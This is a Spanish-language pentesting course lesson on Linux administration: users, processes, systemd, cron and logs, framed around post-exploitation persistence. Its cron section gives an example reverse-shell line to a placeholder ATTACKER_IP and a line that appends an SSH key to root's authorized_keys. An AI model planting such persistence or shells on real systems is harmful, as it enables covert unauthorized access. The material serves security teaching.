# ⚙️ Administración del Sistema

<p align="center">
  <img src="../0-assets/04-admin-sistema.svg" alt="Administración del Sistema" width="100%">
</p>

## Introducción

La administración de sistemas Linux incluye gestión de usuarios, procesos, servicios y tareas programadas. Conocer esto es vital para post-explotación y persistencia.

> **WHY:** Después de comprometer un sistema, necesitas mantener el acceso.  
> **WHAT FOR:** Crear usuarios, programar tareas, gestionar servicios.  
> **IMPACT:** Persistencia y control del sistema comprometido.

---

## 👥 Gestión de Usuarios y Grupos

### Crear y Modificar Usuarios

```bash
# WHY: Administrar cuentas del sistema
# WHAT FOR: Crear backdoors, pivotar entre usuarios
# IMPACT: Persistencia y movimiento lateral

# Crear usuario
sudo useradd -m usuario                    # Con home directory
sudo useradd -m -s /bin/bash usuario       # Con bash shell
sudo adduser usuario                       # Interactivo (más amigable)

# Establecer contraseña
sudo passwd usuario

# Modificar usuario
sudo usermod -aG sudo usuario              # Agregar a grupo sudo
sudo usermod -s /bin/bash usuario          # Cambiar shell
sudo usermod -L usuario                    # Bloquear cuenta
sudo usermod -U usuario                    # Desbloquear cuenta

# Eliminar usuario
sudo userdel usuario                       # Solo usuario
sudo userdel -r usuario                    # + home directory
```

### Gestión de Grupos

```bash
# Crear grupo
sudo groupadd developers

# Agregar usuario a grupo
sudo usermod -aG developers kali

# Ver grupos del usuario
groups kali
id kali

# Eliminar grupo
sudo groupdel developers

# Ver todos los grupos
cat /etc/group
```

### Cambiar de Usuario

```bash
# Cambiar a otro usuario
su - usuario                               # Login completo
su usuario                                 # Solo cambiar

# Ejecutar como root
sudo comando
sudo -i                                    # Shell de root
sudo su -                                  # Alternativa

# Ejecutar como otro usuario
sudo -u www-data comando
```

---

## 🔄 Gestión de Procesos

### Ver Procesos

```bash
# WHY: Ver qué está corriendo en el sistema
# WHAT FOR: Identificar servicios, buscar vectores
# IMPACT: Información para explotación

# Listar procesos
ps aux                                     # Todos los procesos
ps aux | grep apache                       # Filtrar
ps -ef                                     # Formato diferente
ps -ef --forest                            # Árbol de procesos

# Procesos del usuario actual
ps -u kali

# Monitor en tiempo real
top
htop                                       # Más visual (instalar)

# Procesos por uso de recursos
ps aux --sort=-%mem | head                 # Por memoria
ps aux --sort=-%cpu | head                 # Por CPU
```

### Controlar Procesos

```bash
# WHY: Gestionar procesos en ejecución
# WHAT FOR: Matar procesos, ejecutar en background
# IMPACT: Control del sistema

# Matar proceso
kill PID                                   # Señal TERM (15)
kill -9 PID                                # Señal KILL (forzado)
killall nombre_proceso
pkill -f "patron"

# Ejecutar en background
comando &                                  # En background
nohup comando &                            # Sobrevive al logout
comando > /dev/null 2>&1 &                 # Sin salida

# Gestionar jobs
jobs                                       # Ver jobs
fg %1                                      # Traer a foreground
bg %1                                      # Enviar a background
Ctrl+Z                                     # Pausar proceso
```

### Señales de Procesos

| Señal   | Número | Descripción                      |
| ------- | ------ | -------------------------------- |
| SIGHUP  | 1      | Hangup - recargar configuración  |
| SIGINT  | 2      | Interrupt (Ctrl+C)               |
| SIGKILL | 9      | Kill - terminar forzosamente     |
| SIGTERM | 15     | Terminate - terminar limpiamente |
| SIGSTOP | 19     | Stop - pausar proceso            |
| SIGCONT | 18     | Continue - continuar proceso     |

---

## 🖥️ Gestión de Servicios (systemd)

### Comandos systemctl

```bash
# WHY: Controlar servicios del sistema
# WHAT FOR: Habilitar/deshabilitar servicios, persistencia
# IMPACT: Control de qué corre al inicio

# Estado del servicio
sudo systemctl status ssh
sudo systemctl status apache2

# Iniciar/Detener
sudo systemctl start ssh
sudo systemctl stop ssh
sudo systemctl restart ssh
sudo systemctl reload ssh                  # Recargar config

# Habilitar/Deshabilitar al inicio
sudo systemctl enable ssh                  # Iniciar al boot
sudo systemctl disable ssh                 # No iniciar al boot

# Listar servicios
systemctl list-units --type=service
systemctl list-units --type=service --state=running
systemctl list-unit-files --type=service  # Todos (enabled/disabled)
```

### Servicios Importantes

```bash
# Servicios típicos en Kali
sudo systemctl start ssh                   # SSH server
sudo systemctl start apache2               # Web server
sudo systemctl start mysql                 # MySQL/MariaDB
sudo systemctl start postgresql            # PostgreSQL

# Verificar puertos
ss -tlnp                                   # TCP escuchando
ss -ulnp                                   # UDP escuchando
```

---

## ⏰ Tareas Programadas (Cron)

### Entender Cron

```bash
# WHY: Ejecutar comandos automáticamente
# WHAT FOR: Persistencia, automatización de ataques
# IMPACT: Backdoors persistentes

# Formato de cron:
# MIN HORA DIA MES DOW COMANDO
# *   *    *   *   *   comando
# │   │    │   │   │
# │   │    │   │   └── Día de la semana (0-7, 0 y 7 = domingo)
# │   │    │   └────── Mes (1-12)
# │   │    └────────── Día del mes (1-31)
# │   └─────────────── Hora (0-23)
# └──────────────────── Minuto (0-59)
```

### Ejemplos de Cron

```bash
# Cada minuto
* * * * * /path/to/script.sh

# Cada 5 minutos
*/5 * * * * /path/to/script.sh

# Cada hora
0 * * * * /path/to/script.sh

# Cada día a las 3 AM
0 3 * * * /path/to/script.sh

# Cada lunes a las 9 AM
0 9 * * 1 /path/to/script.sh

# Cada primer día del mes
0 0 1 * * /path/to/script.sh
```

### Gestionar Crontabs

```bash
# Ver crontab del usuario actual
crontab -l

# Editar crontab
crontab -e

# Ver crontab de otro usuario (root)
sudo crontab -l -u www-data

# Eliminar crontab
crontab -r
```

### Archivos de Cron del Sistema

```bash
# WHY: Ubicaciones de tareas programadas
# WHAT FOR: Encontrar vectores de escalada
# IMPACT: Modificar scripts ejecutados como root

# Crontab del sistema
cat /etc/crontab

# Directorios de cron
ls -la /etc/cron.d/
ls -la /etc/cron.daily/
ls -la /etc/cron.hourly/
ls -la /etc/cron.weekly/
ls -la /etc/cron.monthly/

# Crontabs de usuarios
ls -la /var/spool/cron/crontabs/
```

### Cron para Pentesting (Ejemplo de Persistencia)

```bash
# ⚠️ SOLO EN ENTORNOS AUTORIZADOS

# Reverse shell cada 5 minutos
*/5 * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'

# Agregar clave SSH cada hora
0 * * * * echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys
```

---

## 📋 Logs del Sistema

### Ubicaciones de Logs

```bash
# WHY: Los logs revelan actividad del sistema
# WHAT FOR: Reconocimiento, borrar huellas
# IMPACT: Detectar actividad, cubrir rastros

# Logs principales
/var/log/syslog              # Mensajes generales del sistema
/var/log/auth.log            # Autenticación (logins, sudo)
/var/log/kern.log            # Kernel
/var/log/dmesg               # Boot messages
/var/log/apache2/            # Apache web server
/var/log/nginx/              # Nginx web server
/var/log/mysql/              # MySQL
/var/log/postgresql/         # PostgreSQL

# Logs binarios (usar comandos específicos)
/var/log/wtmp                # Historial de logins (comando: last)
/var/log/btmp                # Logins fallidos (comando: lastb)
/var/log/lastlog             # Último login (comando: lastlog)
```

### Comandos para Logs

```bash
# Ver logs en tiempo real
tail -f /var/log/auth.log
tail -f /var/log/syslog

# Buscar en logs
grep "Failed password" /var/log/auth.log
grep "sudo" /var/log/auth.log

# Historial de logins
last                         # Logins exitosos
lastb                        # Logins fallidos (root)
lastlog                      # Último login de cada usuario

# Logs con journalctl (systemd)
journalctl                   # Todos los logs
journalctl -u ssh            # Logs de un servicio
journalctl -f                # Seguir en tiempo real
journalctl --since "1 hour ago"
```

---

## 🌐 Configuración de Red

### Archivos de Configuración

```bash
# Interfaces (sistemas modernos con NetworkManager)
/etc/network/interfaces      # Debian tradicional
/etc/netplan/                # Ubuntu moderno

# DNS
cat /etc/resolv.conf         # Servidores DNS

# Hosts locales
cat /etc/hosts               # Resolución local

# Hostname
cat /etc/hostname
hostnamectl
```

### Comandos de Red

```bash
# Interfaces
ip addr show
ip link show

# Rutas
ip route show

# Conexiones activas
ss -tunap
netstat -tunap               # Alternativa legacy

# Firewall (iptables/nftables)
sudo iptables -L -n
sudo iptables -L -n -v

# DNS lookup
dig google.com
nslookup google.com
host google.com
```

---

## 📊 Resumen de Administración

```
┌────────────────────────────────────────────────────────────────┐
│  ADMINISTRACIÓN DEL SISTEMA                                    │
├────────────────────────────────────────────────────────────────┤
│                                                                │
│  USUARIOS:     useradd, usermod, userdel, passwd               │
│                su -, sudo -i, sudo -u usuario                  │
│                                                                │
│  PROCESOS:     ps aux, top, kill, killall                      │
│                comando &, nohup, jobs, fg, bg                  │
│                                                                │
│  SERVICIOS:    systemctl start/stop/restart/enable/disable     │
│                systemctl status servicio                       │
│                                                                │
│  CRON:         crontab -e, crontab -l                          │
│                /etc/crontab, /etc/cron.*/                      │
│                                                                │
│  LOGS:         /var/log/auth.log, syslog                       │
│                tail -f, journalctl, last, lastb                │
│                                                                │
└────────────────────────────────────────────────────────────────┘
```

---

<p align="center">
  <a href="03-comandos-esenciales.md">← Comandos Esenciales</a> |
  <a href="../2-ejercicios/01-navegacion-archivos.md">Siguiente: Ejercicios →</a>
</p>
